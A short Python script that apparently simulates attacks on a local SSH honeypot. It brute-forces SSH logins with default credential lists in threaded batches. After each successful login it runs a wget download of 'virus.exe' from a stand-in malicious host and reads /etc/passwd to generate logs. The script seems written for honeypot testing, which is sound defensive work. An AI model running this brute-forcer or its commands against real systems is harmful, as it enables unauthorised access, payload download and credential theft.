import paramiko
import time
import random
import threading
import sys

# Configuration
TARGET_IP = "127.0.0.1"
TARGET_PORT = 2222 
USERNAMES = ["root", "admin", "service", "user", "guest", "support"]
PASSWORDS = ["123456", "password", "admin123", "root", "toor", "qwerty"]

def attack_attempt():
    user = random.choice(USERNAMES)
    pwd = random.choice(PASSWORDS)
    
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    
    try:
        sys.stdout.write(f"\r[*] Attacking {user}@{TARGET_IP}:{TARGET_PORT}...")
        sys.stdout.flush()
        client.connect(TARGET_IP, port=TARGET_PORT, username=user, password=pwd, timeout=5)
        print(f"\n[!] SUCCESS: Logged in as {user}/{pwd}")
        
        # Run some commands to generate logs
        stdin, stdout, stderr = client.exec_command("uname -a")
        client.exec_command("wget http://malicious-site.com/virus.exe")
        client.exec_command("cat /etc/passwd")
        time.sleep(1)
        client.close()
    except paramiko.AuthenticationException:
        pass
    except Exception as e:
        print(f"\n[!] Connection Error: {e}. Is Docker running on port 2222?")

def start_simulation(count=50):
    print(f"\nStarting Attack Simulation: {count} attempts...")
    for i in range(count):
        t = threading.Thread(target=attack_attempt)
        t.start()
        time.sleep(1.0) # Slow down to 1 second per request to behave
    print("\nSimulation batch dispatched.")

if __name__ == "__main__":
    while True:
        start_simulation(5) # Reduce batch size to 5
        time.sleep(10)
